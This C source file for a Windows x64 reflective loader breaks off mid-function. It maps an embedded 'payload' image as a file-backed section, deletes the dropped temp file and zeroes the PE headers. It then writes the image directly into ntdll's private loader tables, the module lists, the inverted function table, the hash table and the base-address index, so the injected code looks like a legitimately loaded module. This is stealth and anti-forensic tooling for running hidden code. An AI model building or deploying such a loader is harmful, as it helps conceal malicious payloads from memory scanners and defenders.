#include <windows.h>
#include <stdarg.h>
#include <stdint.h>

#ifndef PVK_ENTRY
#define PVK_ENTRY 0x1400
#endif

__attribute__((section(".text"), used, aligned(16)))
#ifndef PVK_STASH_SIZE
#define PVK_STASH_SIZE (1024*1024)
#endif
const unsigned char g_stash[PVK_STASH_SIZE] = {0};

static HANDLE g_f;
static HANDLE g_ef;
#define EL(x) if (g_ef) { DWORD _e; WriteFile(g_ef, x, (DWORD)lstrlenA(x), &_e, 0); }
static volatile int g_erase_left = 0;
static uint32_t g_map_size;
static int g_used_image;
static void *g_img_base;   /* the mapped payload view, needed to unmap it */
static void *g_hold;
static void *g_baseidx;
static unsigned char *g_baseidx_hdr;
void logmsg(const char *f, ...){char b[400];va_list a;va_start(a,f);int n=wvsprintfA(b,f,a);va_end(a);
 if(n>0){b[n]=13;b[n+1]=10;DWORD w;if(g_f)WriteFile(g_f,b,n+2,&w,0);}}

/* ---------- minimal PE mapper ---------- */
typedef struct {
    unsigned int size;
    unsigned int irva;
    unsigned int prev_off;
    unsigned int prev_va;
    unsigned int tls_rva;      /* TLS directory  */
    unsigned int tls_size;
    unsigned int exc_rva;      /* exception dir  */
    unsigned int exc_size;
    unsigned int nsec;        /* for the protection replay */
    unsigned int sect_off;    /* RVA of the section table, saved */
    unsigned int data_va;     /* real .data virtual address */
    unsigned int rs_rva;      /* resource dir  */
    unsigned int rs_size;
    unsigned int ex_rva;      /* export dir    */
    unsigned int ex_size;
    unsigned int sec_rva;     /* certificate (file offset, not RVA) */
    unsigned int sec_size;
    unsigned int dbg_rva;     /* debug directory   */
    unsigned int dbg_size;
    unsigned int lcfg_rva;    /* load config       */
    unsigned int lcfg_size;
} IMG;


/* map IMAGE_SCN_* to a PAGE_* protection */
static DWORD prot_of(uint32_t ch)
{
    int r = (ch & 0x40000000) != 0, w = (ch & 0x80000000) != 0, x = (ch & 0x20000000) != 0;
    if (x) return w ? PAGE_EXECUTE_READWRITE : (r ? PAGE_EXECUTE_READ : PAGE_EXECUTE);
    if (w) return PAGE_READWRITE;
    if (r) return PAGE_READONLY;
    return PAGE_NOACCESS;
}

/* apply protection per section, like the loader would */
static void apply_prot(unsigned char *base, IMG *m)
{
    unsigned char *st = base + m->sect_off;
    {
        MEMORY_BASIC_INFORMATION a1, a2;
        VirtualQuery(base, &a1, sizeof a1);
        VirtualQuery(base + 0x1000, &a2, sizeof a2);
        logmsg("AP base=%p @0 st=%lx @1000 st=%lx size=%u", base, a1.State, a2.State, m->size);
    }
    int seen = 0;
    for (unsigned int i = 0; i < m->nsec; i++) {
        uint32_t vs = *(uint32_t *)(st + 40*i + 8);
        uint32_t va = *(uint32_t *)(st + 40*i + 12);
        uint32_t ch = *(uint32_t *)(st + 40*i + 36);
        if (!va || !vs) continue;
        DWORD p = prot_of(ch);
        if (p == PAGE_EXECUTE) p = PAGE_EXECUTE_READ;   /* shared views need R */
        if (getenv("PVK_RWX")) p = PAGE_EXECUTE_READWRITE;
        DWORD old = 0;
        uint32_t pv = vs;
        if (va + pv > m->size) pv = m->size - va;
        if (!pv) continue;
        BOOL ok = VirtualProtect(base + va, pv, p, &old);
        if (!ok && i == 0) {
            DWORD o2 = 0;
            MEMORY_BASIC_INFORMATION mb;
            VirtualQuery(base + va, &mb, sizeof mb);
            logmsg("  dbg: va=%x pv=%u size=%u rgn=%zx st=%lx ty=%lx pr=%lx",
                   va, pv, m->size, mb.RegionSize, mb.State, mb.Type, mb.Protect);
            BOOL whole = VirtualProtect(base, 0x2000, PAGE_EXECUTE_READWRITE, &o2);
            logmsg("  dbg: whole-image protect %d (%lu)", whole, whole?0:GetLastError());
            BOOL again = VirtualProtect(base + va, pv, p, &o2);
            logmsg("  dbg: retry %d (%lu)", again, again?0:GetLastError());
        }
        if (i < 4) logmsg("  sec%u va=%x vs=%u ch=%08x -> %s (%lu)", i, va, vs, ch, ok?"ok":"FAIL", ok?0:GetLastError());
        if (ok) seen++;
    }
    {
        MEMORY_BASIC_INFORMATION z;
        VirtualQuery(base + 0x1000, &z, sizeof z);
        logmsg("prot: nsec=%u off=%u seen=%d .textprot=%lx", m->nsec, m->sect_off, seen, z.Protect);
    }
}


/* --- native section mapping so the region is MEM_IMAGE, not MEM_PRIVATE --- */
typedef long (__stdcall *pNtCreateSection)(void **, unsigned long, void *, long long *, unsigned long, unsigned long, void *);
typedef long (__stdcall *pNtMapViewOfSection)(void *, void *, void **, uintptr_t, uintptr_t, long long *, uintptr_t *, unsigned long, unsigned long, unsigned long);

static pNtCreateSection   g_ntCreate;
static pNtMapViewOfSection g_ntMap;
static pNtMapViewOfSection g_ntUnmap;
typedef long (__stdcall *pNtUnmapViewOfSection)(void *, void *);
static pNtUnmapViewOfSection g_ntUnmapV;
static char g_temp_file[MAX_PATH];   /* deleted again after unmap: the section holds it open */
static char g_temp_dir[MAX_PATH];
void pvk_temp_cleanup(void);

static int nt_ready(void)
{
    HMODULE nt = LoadLibraryA("ntdll.dll");
    if (!nt) return 0;
    g_ntCreate = (pNtCreateSection)GetProcAddress(nt, "NtCreateSection");
    g_ntMap    = (pNtMapViewOfSection)GetProcAddress(nt, "NtMapViewOfSection");
    g_ntUnmapV = (pNtUnmapViewOfSection)GetProcAddress(nt, "NtUnmapViewOfSection");
    return g_ntCreate && g_ntMap && g_ntUnmapV;
}

/* the temp file cannot go while the SECTION is alive - the view was only one
   user.  The section handle is kept for exactly this: close it, then delete. */
static void *g_section;
void pvk_temp_cleanup(void);
void pvk_temp_cleanup(void)
{
    if (!g_temp_file[0]) return;
    /* the view keeps the file open: unmap it first (the payload has returned) */
    if (g_used_image && g_img_base) {
        HMODULE ntc = GetModuleHandleA("ntdll.dll");
        if (!g_ntUnmapV && ntc) g_ntUnmapV = (pNtUnmapViewOfSection)GetProcAddress(ntc, "NtUnmapViewOfSection");
    }
    if (g_used_image && g_img_base && g_ntUnmapV) {
        /* NtUnmapViewOfSection(ProcessHandle, BaseAddress); -1 = current process */
        long nt = g_ntUnmapV((void *)(intptr_t)-1, g_img_base);
        logmsg("temp cleanup unmap %ld", nt);
        if (!nt) g_used_image = 0;
    }
    if (g_section) {
        typedef BOOL (__stdcall *pClose)(HANDLE);
        pClose cl = (pClose)GetProcAddress(GetModuleHandleA("kernel32.dll"), "CloseHandle");
        if (cl) cl(g_section);
        g_section = 0;
    }
    for (int i = 0; i < 5; i++) {
        SetFileAttributesA(g_temp_file, FILE_ATTRIBUTE_NORMAL);
        if (DeleteFileA(g_temp_file)) { g_temp_file[0] = 0; return; }
        Sleep(20);
    }
    logmsg("temp cleanup failed %lu", GetLastError());
}

/* SEC_IMAGE needs a file handle, so drop the payload to %TEMP% first, map it,
   then delete the file. Falls back to SEC_COMMIT+VirtualAlloc when the temp
   path is unavailable. */
static void *map_image(uint32_t size, uint64_t want, unsigned char *blob, int *exact)
{
    char tmp[MAX_PATH], tmpf[MAX_PATH];
    DWORD n = GetTempPathA(MAX_PATH, tmp);
    if (!n) { logmsg("temp path unavailable"); return 0; }
    GetTempFileNameA(tmp, "pvk", 0, tmpf);
    lstrcpynA(g_temp_file, tmpf, MAX_PATH);
    lstrcpynA(g_temp_dir, tmp, MAX_PATH);

    HANDLE f = CreateFileA(tmpf, GENERIC_WRITE, FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE, 0, CREATE_ALWAYS, 0, 0);
    if (f == INVALID_HANDLE_VALUE) { logmsg("temp create %lu", GetLastError()); return 0; }
    DWORD w = 0;
    WriteFile(f, blob, size, &w, 0);
    CloseHandle(f);
    if (w != size) { logmsg("temp short write %lu/%u", w, size); DeleteFileA(tmpf); return 0; }

    /* DELETE_ON_CLOSE: the kernel removes it when the section handle goes, so no
       stale temp files are left even if the payload never returns cleanly */
    HANDLE h = CreateFileA(tmpf, GENERIC_READ|GENERIC_WRITE|DELETE, FILE_SHARE_READ|FILE_SHARE_WRITE|FILE_SHARE_DELETE, 0, OPEN_EXISTING, FILE_FLAG_DELETE_ON_CLOSE, 0);
    if (h == INVALID_HANDLE_VALUE) { logmsg("temp reopen %lu", GetLastError()); DeleteFileA(tmpf); return 0; }

    /* free the reservation right before mapping: SEC_IMAGE needs the address
       empty, and a fresh reservation makes the kernel prefer it */
    if (want) {
        g_hold = VirtualAlloc((void *)(uintptr_t)want, size + 0x2000, MEM_RESERVE, PAGE_READWRITE);
        if (g_hold) VirtualFree(g_hold, 0, MEM_RELEASE);
        g_hold = 0;
    }
    void *sect = 0;
    long long maxsz = 0;
    long nt = g_ntCreate(&sect, 0x10000000u, 0, &maxsz, 4, 0x1000000 /*SEC_IMAGE*/, h);
    g_section = sect;
    CloseHandle(h);
    DeleteFileA(tmpf);
    if (nt) { logmsg("NtCreateSection(SEC_IMAGE) %ld", nt); return 0; }

    /* SEC_IMAGE ignores the hint, so reserve the base to force placement */
    void *view = (void *)(uintptr_t)want;
    uintptr_t vlen = (uintptr_t)size;
    nt = g_ntMap(sect, (void *)-1, &view, 0, 0, 0, &vlen, 1, 0, PAGE_READWRITE);
    if (nt) {
        if (want) {
            view = 0;
            nt = g_ntMap(sect, (void *)-1, &view, 0, 0, 0, &vlen, 1, 0, PAGE_READWRITE);
        }
        if (nt) { logmsg("NtMapViewOfSection %ld", nt); return 0; }
    }
    *exact = ((uintptr_t)view == want);
    g_used_image = 1;
    g_img_base = view;
    logmsg("image mapped at %p exact=%d", view, *exact);
    return view;
}
static void *map_pe(unsigned char *model, IMG *out, void **out_entry, int *out_exact)
{
    if (model[0] != 'M' || model[1] != 'Z') { logmsg("bad MZ"); return 0; }
    uint32_t pe = *(uint32_t *)(model + 0x3C);
    if (*(uint32_t *)(model + pe) != 0x4550) { logmsg("bad NT"); return 0; }
    unsigned char *opt = model + pe + 24;
    if (*(uint16_t *)opt != 0x20b) { logmsg("not PE32+"); return 0; }

    uint32_t size = *(uint32_t *)(opt + 56);
    uint32_t text_first = 0;
    (void)text_first;
    uint32_t entry = *(uint32_t *)(opt + 16);
    unsigned short nsec = *(unsigned short *)(model + pe + 6);
    unsigned short optsz = *(unsigned short *)(model + pe + 20);

    /* try to land on the image's own base so no relocation is needed */
    uint64_t want = *(uint64_t *)(opt + 24);
    int exact = 0;
    void *base = 0;
    if (nt_ready()) base = map_image(size, want, model, &exact);
    if (!base) {
        logmsg("section map unavailable, VirtualAlloc fallback");
        base = VirtualAlloc((void *)(uintptr_t)want, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        exact = (base != 0);
        if (!base) base = VirtualAlloc(0, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    }
    if (!base) { logmsg("alloc fail %lu", GetLastError()); return 0; }
    *out_exact = exact;
    logmsg("base %p exact=%d", base, exact);

    /* the header has to live in the image too - imports, TLS, unwinds and the
       section table are all read from it before it gets destroyed */
    uint32_t hdr_len = pe + 24 + optsz + nsec * 40;
    if (hdr_len > size) hdr_len = size;
    if (!g_used_image) memcpy((unsigned char *)base, model, hdr_len);

    unsigned char *st = opt + optsz;
    for (unsigned short i = 0; i < nsec && !g_used_image; i++) {
        uint32_t vs  = *(uint32_t *)(st + 40*i + 8);   /* virtual size   */
        uint32_t va  = *(uint32_t *)(st + 40*i + 12);  /* virtual address*/
        uint32_t rs  = *(uint32_t *)(st + 40*i + 16);  /* raw size       */
        uint32_t rp  = *(uint32_t *)(st + 40*i + 20);  /* raw pointer    */
        if (!va || va >= size) continue;
        uint32_t n = rs ? (rs < vs ? rs : vs) : vs;
        if (!n) continue;
        if (va + n > size) n = size - va;
        memcpy((unsigned char *)base + va, model + rp, n);
    }
    out->size = size;
    out->irva = *(uint32_t *)(opt + 120);
    out->prev_off = pe + 24 + optsz + nsec * 40;      /* header length to wipe */
    out->prev_va  = *(uint32_t *)(opt + 16);          /* entry RVA, saved */
    out->tls_rva  = *(uint32_t *)(opt + 112 + 8*9);   /* TLS directory    */
    out->tls_size = *(uint32_t *)(opt + 112 + 8*9 + 4);
    out->exc_rva  = *(uint32_t *)(opt + 112 + 8*3);   /* exception dir    */
    out->exc_size = *(uint32_t *)(opt + 112 + 8*3 + 4);
    out->rs_rva   = *(uint32_t *)(opt + 112 + 8*2);
    out->rs_size  = *(uint32_t *)(opt + 112 + 8*2 + 4);
    out->ex_rva   = *(uint32_t *)(opt + 112 + 8*0);
    out->ex_size  = *(uint32_t *)(opt + 112 + 8*0 + 4);
    out->sec_rva  = *(uint32_t *)(opt + 112 + 8*4);
    out->sec_size = *(uint32_t *)(opt + 112 + 8*4 + 4);
    out->dbg_rva  = *(uint32_t *)(opt + 112 + 8*6);
    out->dbg_size = *(uint32_t *)(opt + 112 + 8*6 + 4);
    out->lcfg_rva = *(uint32_t *)(opt + 112 + 8*10);
    out->lcfg_size= *(uint32_t *)(opt + 112 + 8*10 + 4);
    out->nsec     = nsec;
    out->sect_off = pe + 24 + optsz;                   /* RVA of the section table */
    {
        unsigned char *st0 = opt + optsz;
        for (unsigned short q = 0; q < nsec; q++) {
            if (st0[40*q] == '.' && st0[40*q+1] == 'd' && st0[40*q+2] == 'a') {
                out->data_va = *(uint32_t *)(st0 + 40*q + 12);
                break;
            }
        }
    }
    *out_entry = (unsigned char *)base + entry;
    return base;
}

static int wipe(unsigned char *base, unsigned char *model)
{
    uint32_t pe = *(uint32_t *)(model + 0x3C);
    unsigned short nsec = *(unsigned short *)(model + pe + 6);
    unsigned short optsz = *(unsigned short *)(model + pe + 20);
    uint32_t hdr = pe + 24 + optsz + nsec * 40;
    SecureZeroMemory(base, hdr);
    return 0;
}


static void do_reloc(unsigned char *base, unsigned char *model)
{
    uint32_t pe = *(uint32_t *)(model + 0x3C);
    unsigned char *opt = model + pe + 24;
    uint64_t want = *(uint64_t *)(opt + 24);           /* preferred image base */
    int64_t  diff = (int64_t)((uint64_t)base - want);
    if (!diff) { logmsg("no reloc needed"); return; }

    uint32_t rrva = *(uint32_t *)(opt + 112), rsz = *(uint32_t *)(opt + 116);
    if (!rrva || !rsz) { logmsg("no reloc dir"); return; }

    uint32_t off = 0; int n = 0;
    while (off < rsz) {
        unsigned char *blk = base + rrva + off;
        uint32_t page = *(uint32_t *)blk, bsz = *(uint32_t *)(blk + 4);
        if (!bsz) break;
        unsigned short cnt = (unsigned short)((bsz - 8) / 2), *e = (unsigned short *)(blk + 8);
        for (unsigned short k = 0; k < cnt; k++) {
            unsigned short t = e[k] >> 12, pos = e[k] & 0xFFF;
            unsigned char *fx = base + page + pos;
            if (t == 10) { *(uint64_t *)fx = (uint64_t)((int64_t)*(uint64_t *)fx + diff); n++; }
            else if (t == 3) { *(uint32_t *)fx = (uint32_t)(*(int32_t *)fx + (int32_t)diff); n++; }
        }
        off += bsz;
    }
    logmsg("reloc ok (%d entries, diff %lld)", n, (long long)diff);
}


/* ---- link / unlink the mapped image into the PEB module list ---- */
typedef struct _LDR_ENT { LIST_ENTRY inload, instack, ininit; } LDR_ENT2;

typedef struct { USHORT Length, MaximumLength; WCHAR *Buffer; } USTR;
/* real x64 _LDR_DATA_TABLE_ENTRY (0x138): links at 0x0/0x10/0x20, then
   DllBase 0x30, EntryPoint 0x38, SizeOfImage 0x40, names 0x48/0x58, Flags 0x68 */


/* NT structures we need, kept minimal */
/* real x64 _LDR_DATA_TABLE_ENTRY (0x138) - offsets from Vergilius 25H2:
   links 0x0/0x10/0x20, DllBase 0x30, EntryPoint 0x38, SizeOfImage 0x40,
   FullDllName 0x48, BaseDllName 0x58, Flags 0x68 */
typedef struct {
    LIST_ENTRY InLoadOrder;
    LIST_ENTRY InMemoryOrder;
    LIST_ENTRY InInitOrder;
    void      *DllBase;
    void      *EntryPoint;
    unsigned int SizeOfImage;
    unsigned int pad0;
    USTR FullDllName;
    USTR BaseDllName;
    unsigned int Flags;
    unsigned char tail[0x138 - 0x6C];
} LDR_ENTRY_MIN;

/* register the mapped image on the loader lists so EnumProcessModules sees it */

/* find the module base-address RB tree inside ntdll's data section.
   RTL_RB_TREE is { Root, Min, Max } - we validate Root looks like an entry. */

/* insert an entry into LdrpModuleBaseAddressIndex, keyed on DllBase */
/* The module index is a single XOR-encoded root pointer inside .mrdata, and the
   node itself lives in the entry at +0xC8. Decode/encode must mirror ntdll. */
/* layout verified against ntdll at runtime: DllBase at +0x30, hash at +0x38 */
typedef struct { void *L, *R; unsigned char pad[32]; void *DllBase; uintptr_t Hash; } IDXNODE;



/* ---- exported self-base resolution (works even when ntdll refuses) ---- */
unsigned int g_export_rva = 0, g_export_sz = 0;
static void *g_self_base = 0;
static unsigned int g_self_size = 0;

static void *peb_self_lookup(uintptr_t any_inside)
{
    unsigned char *peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    unsigned char *ldr = *(unsigned char **)(peb + 0x18);
    if (!ldr) return 0;
    unsigned char *head = *(unsigned char **)(ldr + 0x10);
    unsigned char *sent = ldr + 0x10;
    unsigned char *cur = head;
    for (int n = 0; cur && cur != sent && n < 200; n++) {
        void *b = *(void **)(cur + 0x30);
        unsigned int sz = *(unsigned int *)(cur + 0x40);
        if (b && (uintptr_t)any_inside >= (uintptr_t)b &&
            (uintptr_t)any_inside < (uintptr_t)b + (sz ? sz : 0x1000))
            return b;
        cur = *(unsigned char **)cur;
    }
    return 0;
}

__declspec(dllexport) void *pvk_self_base(void)
{
    if (g_self_base) return g_self_base;
    void *bywalk = peb_self_lookup((uintptr_t)&pvk_self_base);
    if (bywalk) logmsg("self base via PEB walk %p", bywalk);
    return g_self_base = bywalk;
}

__declspec(dllexport) unsigned int pvk_export_rva(void) { return g_export_rva; }

__declspec(dllexport) unsigned int pvk_self_size(void)
{
    if (!g_self_base) pvk_self_base();
    if (!g_self_base || g_self_size) return g_self_size;
    unsigned char *b = (unsigned char *)g_self_base;
    unsigned int sz = *(unsigned int *)(b + 0x3C);
    g_self_size = *(unsigned int *)(b + sz + 24 + 56);
    return g_self_size;
}

/* Insert (base,size) into KiUserInvertedFunctionTable so RtlPcToFileHeader -
   and therefore GetModuleHandleEx(FROM_ADDRESS) - resolves the module. Entries
   are { Base, Size } at +0x10, 0x10 apart; count at +0x08. The table lives in
   .mrdata, so it must be flipped writable first. */
/* IFT entry is 24 bytes: {ExceptionDirectory, ImageBase, ImageSize, Size},
   sorted ascending by ImageBase. Header: Count +0x00, MaxCount +0x04,
   Counter +0x08, Overflow +0x0C. RtlPcToFileHeader returns ImageBase. */
static int ift_insert(unsigned char *base, uint32_t size)
{
    HMODULE nt = GetModuleHandleA("ntdll.dll");
    if (!nt) return 0;
    typedef long (__stdcall *pProtMrdata)(int);
    pProtMrdata prot = (pProtMrdata)GetProcAddress(nt, "LdrProtectMrdata");
    unsigned char *ift = (unsigned char *)GetProcAddress(nt, "KiUserInvertedFunctionTable");
    if (!ift) { logmsg("IFT symbol missing"); return 0; }

    volatile unsigned int *cnt = (volatile unsigned int *)((unsigned char *)ift);
    unsigned int *mx  = (unsigned int *)((unsigned char *)ift + 0x04);
    unsigned int *ctr = (unsigned int *)((unsigned char *)ift + 0x08);
    unsigned char *ovf = (unsigned char *)ift + 0x0C;
    logmsg("IFT count=%u max=%u ctr=%u ovf=%u", *cnt, *mx, *ctr, *ovf);
    unsigned int n0 = *cnt;
    if (*mx && n0 >= *mx) { *ovf = 1; logmsg("IFT full"); return 0; }

    unsigned int lf = *(unsigned int *)(base + 0x3C);
    unsigned int exc_rva = *(unsigned int *)(base + lf + 24 + 112 + 8*3);
    unsigned int exc_sz  = *(unsigned int *)(base + lf + 24 + 112 + 8*3 + 4);
    logmsg("exc rva=%x size=%x", exc_rva, exc_sz);

    /* take the IFT lock: lookup paths take it shared, so writes must be exclusive */
    unsigned char *lock = (unsigned char *)nt + 0x16D500;
    typedef void (__stdcall *pAcq)(void *);
    pAcq acq = (pAcq)GetProcAddress(nt, "RtlAcquireSRWLockExclusive");
    typedef void (__stdcall *pRel)(void *);
    pRel rel = (pRel)GetProcAddress(nt, "RtlReleaseSRWLockExclusive");
    if (0 && acq) acq(lock);

    DWORD op = 0;
    {
        MEMORY_BASIC_INFORMATION mbi;
        VirtualQuery(ift, &mbi, sizeof mbi);
        logmsg("mrdata prot=%lx type=%lx state=%lx", mbi.Protect, mbi.Type, mbi.State);
    }
    BOOL vp1 = VirtualProtect(ift, 0x10 + 512 * 0x18, PAGE_READWRITE, &op);
    logmsg("VirtualProtect -> %d op=%lx err=%lu", vp1, op, vp1 ? 0 : GetLastError());
    if (prot) prot(0);

    /* find insertion point: entries sorted by ImageBase ascending */
    unsigned char *ents = (unsigned char *)ift + 0x10;
    unsigned int n = n0;
    unsigned int pos = 0;
    /* table must be sorted ascending by ImageBase for the binary search */
    {
        for (unsigned int a = 1; a < n; a++) {
            unsigned char tmp[0x18];
            memcpy(tmp, ents + a*0x18, 0x18);
            uintptr_t kv; memcpy(&kv, tmp + 0x08, sizeof kv);
            unsigned int b = a;
            while (b > 0) {
                uintptr_t pv; memcpy(&pv, ents + (b-1)*0x18 + 0x08, sizeof pv);
                if (pv <= kv) break;
                memcpy(ents + b*0x18, ents + (b-1)*0x18, 0x18);
                b--;
            }
            memcpy(ents + b*0x18, tmp, 0x18);
        }
        pos = n;
        uintptr_t mine = (uintptr_t)base;
        for (unsigned int q = 0; q < n; q++) {
            uintptr_t v; memcpy(&v, ents + q*0x18 + 0x08, sizeof v);
            if (v >= mine) { pos = q; break; }
        }
    }
    logmsg("IFT n=%u pos=%u mine=%p", n, pos, (void*)base);
    for (unsigned int z = 0; z < n && z < 20; z++) {
        uintptr_t bb; unsigned int ss;
        memcpy(&bb, ents + z*0x18 + 0x08, sizeof bb);
        memcpy(&ss, ents + z*0x18 + 0x10, sizeof ss);
        logmsg("  pre%d %p %x", z, (void*)bb, ss);
    }
    if (pos < n)
        memmove(ents + (pos+1)*0x18, ents + pos*0x18, (size_t)(n - pos) * 0x18);

    unsigned char *en = ents + pos*0x18;
    *(void **)en        = base + exc_rva;   /* ExceptionDirectory */
    *(void **)(en + 0x08) = base;           /* ImageBase */
    *(unsigned int *)(en + 0x10) = size;    /* ImageSize */
    *(unsigned int *)(en + 0x14) = exc_sz;  /* size of exception dir */
    __sync_synchronize();
    *cnt = n + 1;
    __sync_synchronize();
    (*ctr)++;

    DWORD old2 = 0;
    VirtualProtect(ift, 0x10 + (*mx ? *mx : 512) * 0x18, op, &old2);
    if (prot) prot(1);
    if (0 && rel) rel(lock);
    logmsg("IFT inserted idx %u base %p size %x", pos, base, size);

    /* self-verify: the table is MRDATA and can be regenerated under us, so
       write, test, and rewrite until the kernel actually resolves us. */
    typedef void *(__stdcall *pPc)(void *, void *);
    pPc pc = (pPc)GetProcAddress(nt, "RtlPcToFileHeader");
    if (pc) {
        for (int attempt = 0; attempt < 40; attempt++) {
            void *o = 0;
            if (pc((void *)base, &o) && o == base) {
                logmsg("IFT verified on attempt %d", attempt);
                return 1;
            }
            /* re-write in place: find us again (index may have shifted) */
            DWORD o2 = 0;
            VirtualProtect(ift, 0x10 + 512 * 0x18, PAGE_READWRITE, &o2);
            unsigned int m2 = *cnt;
            unsigned int at2 = 0xFFFFFFFF;
            for (unsigned int q = 0; q < m2; q++) {
                uintptr_t v; memcpy(&v, ents + q*0x18 + 0x08, sizeof v);
                if (v == (uintptr_t)base) { at2 = q; break; }
            }
            if (at2 == 0xFFFFFFFF) {
                if (m2 < *mx) { at2 = m2; *cnt = m2 + 1; }
                else at2 = m2 - 1;
            }
            unsigned char *en2 = ents + at2*0x18;
            *(void **)en2 = base + exc_rva;
            *(void **)(en2 + 0x08) = base;
            *(unsigned int *)(en2 + 0x10) = size;
            *(unsigned int *)(en2 + 0x14) = exc_sz;
            __sync_synchronize();
            if (attempt % 8 == 0) logmsg("IFT retry %d (count=%u)", attempt, *cnt);
        }
        logmsg("IFT verify FAILED after retries");
        return 0;
    }
    return 1;
}


/* Insert into LdrpHashTable so GetModuleHandle(name) resolves. The table is a
   32-bucket LIST_ENTRY array; locate it from an already-linked entry's
   HashLinks (+0x70 -> bucket), bucket = table + (hash & 31) * 16. */
static int hash_insert(LDR_ENTRY_MIN *e)
{
    typedef long (__stdcall *pPM)(int);
    HMODULE ntm = GetModuleHandleA("ntdll.dll");
    pPM prot = ntm ? (pPM)GetProcAddress(ntm, "LdrProtectMrdata") : 0;
    unsigned char *peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    unsigned char *ldr = *(unsigned char **)(peb + 0x18);
    unsigned char *p0 = *(unsigned char **)(ldr + 0x10);
    if (!p0) return 0;

    /* derive from ntdll's entry - it is always present and always hashed */
    unsigned char *end = p0;
    unsigned char *cur = *(unsigned char **)p0;
    HMODULE ntm0 = GetModuleHandleA("ntdll.dll");
    void *tbl = 0;
    logmsg("hs: first %p end %p", cur, end);
    for (int k = 0; k < 12 && cur && cur != end; k++) {
        MEMORY_BASIC_INFORMATION mb;
        if (!VirtualQuery(cur, &mb, sizeof mb) || mb.State != MEM_COMMIT) break;
        if (*(void **)(cur + 0x30) != (void *)ntm0) { cur = *(unsigned char **)cur; continue; }
        unsigned char *hl = *(unsigned char **)(cur + 0x70);
        unsigned int hh = *(unsigned int *)(cur + 0x108);
        logmsg("hs %d e=%p hl=%p hh=%x", k, cur, hl, hh);
        if (hl && (uintptr_t)hl > 0x10000 && hh) {
            tbl = (unsigned char *)hl - (hh & 31) * 16;
            break;
        }
        cur = *(unsigned char **)cur;
    }
    if (!tbl) { logmsg("hash table not found"); return 0; }
    logmsg("hs tbl %p namelen %u", tbl, e->BaseDllName.Length);

    /* hash the name actually stored in this entry, via the OS routine */
    /* loader hash: h = h*0x1003f + uppercase(char) - matches LdrGetDllHandleByName */
    uint32_t h = 0;
    for (unsigned int k = 0; k < e->BaseDllName.Length / 2; k++) {
        WCHAR c = e->BaseDllName.Buffer[k];
        if (c >= L'a' && c <= L'z') c -= 32;
        h = h * 0x1003fu + (uint32_t)c;
    }
    logmsg("hs name='%.16ls' hash=%x", e->BaseDllName.Buffer, h);
    *(uint32_t *)((unsigned char *)e + 0x108) = h;
    logmsg("hs wrote hash %x flags_before=%x", h, *(uint32_t *)((unsigned char *)e + 0x68));
    *(uint32_t *)((unsigned char *)e + 0x68) = 0x0020A2C4;
    *(uint16_t *)((unsigned char *)e + 0x6C) = 0xFFFF;   /* nt has 0000ffff here */
    /* DdagNode state must be >= 7 or the lookup rejects the match */
    {
        unsigned char *dd = *(unsigned char **)((unsigned char *)e + 0x98);
        if (dd) *(uint32_t *)(dd + 0x38) = 9;
    }
    logmsg("hs flags_after=%x", *(uint32_t *)((unsigned char *)e + 0x68));

    /* LdrpHashTable is always 32 buckets; the loader indexes with hash & 0x1F.
       (An earlier version used %22 and the entry landed where lookups never go.) */
    unsigned int live = 0;
    for (unsigned int z = 0; z < 32; z++) {
        unsigned char *bp = (unsigned char *)tbl + z * 16;
        void *v = *(void **)bp;
        if (v) live = z + 1;
    }
    logmsg("hs live slots %u", live);
    unsigned int bi = h & 31;
    unsigned char *bucket = (unsigned char *)tbl + bi * 16;
    logmsg("hs h=%x idx=%u tbl=%p bucket=%p", h, bi, tbl, bucket);
    if (prot) prot(0);
    DWORD op = 0;
    VirtualProtect(bucket, 0x10, PAGE_READWRITE, &op);
    unsigned char *first = *(unsigned char **)bucket;
    unsigned char *hl = (unsigned char *)e + 0x70;

    *(unsigned char **)hl = first ? first : bucket;      /* Flink */
    *(unsigned char **)(hl + 8) = bucket;                /* Blink  */
    if (first) *(unsigned char **)(first + 8) = hl;      /* old first->Blink */
    *(unsigned char **)bucket = hl;

    DWORD o2 = 0;
    VirtualProtect(bucket, 0x10, op, &o2);
    if (prot) prot(1);
    logmsg("hash inserted tbl=%p idx=%u", tbl, bi);
    return 1;
}

/* Walk LdrpModuleBaseAddressIndex from the PEB slot and splice our entry in.
   The node lives inside the entry at +0xC8; the tree only needs Left/Right. */
static unsigned char *find_ldr_entry(void *dllbase);
static int index_insert_by_base(void *base, LDR_ENTRY_MIN *e)
{
    /* LdrpModuleBaseAddressIndex is an RTL_RB_TREE { Root, Min, Max } at a
       build-specific ntdll RVA (found by find_base_index).  A real insert has
       to (1) hang the node off the parent's left/right slot, and (2) fix
       Min/Max - LdrpModuleIndexBaseLookup walks Min for lower bounds and the
       loader validates both.  Leaving Min/Max stale is what crashed
       AmsiInitialize (it walks the index for amsi.dll) while everything else
       still worked. */
    void *root = g_baseidx;
    if (!root) { logmsg("no base index root"); return 0; }
    unsigned char *peb = 0;
    /* recover the tree header: find_base_index returned the Root pointer, and
       the header is the slot that held it - cached separately. */
    unsigned char *hdr = g_baseidx_hdr;
    if (!hdr) { logmsg("no base index header"); return 0; }

    /* Copy a REAL node's shape first (kernel32's), then override the fields we
       own.  The loader reads more than {L,R,DllBase,Hash} out of a node while
       walking the index, so a hand-made zeroed node crashes it later (e.g. on
       the next LoadLibrary). */
    /* The entry<->node deltas are build-specific.  Validate them without
       walking the tree (a garbage child pointer there is an instant AV):
       take the root node, read its DllBase, find that module's real loader
       entry, and check the two offsets agree.  If this Windows build lays the
       structures out differently we bail instead of corrupting the loader. */
    {
        IDXNODE *rootn = (IDXNODE *)root;
        void *rdll = rootn->DllBase;
        unsigned char *rent = find_ldr_entry(rdll);
        long off = rent ? (long)((unsigned char *)rootn - rent) : -1;
        if (!rent || off != 0xC8) {
            logmsg("layout check FAILED: root=%p dll=%p entry=%p delta=%ld (want 0xC8) - not linking",
                   rootn, rdll, rent, off);
            return 0;
        }
        logmsg("layout check ok: index node at entry+0x%lx (root dll=%p)", off, rdll);
    }
    IDXNODE *node = (IDXNODE *)((unsigned char *)e + 0xC8);
    {
        unsigned char *k = (unsigned char *)GetModuleHandleA("kernel32.dll");
        void *kreal = 0;
        if (k) {
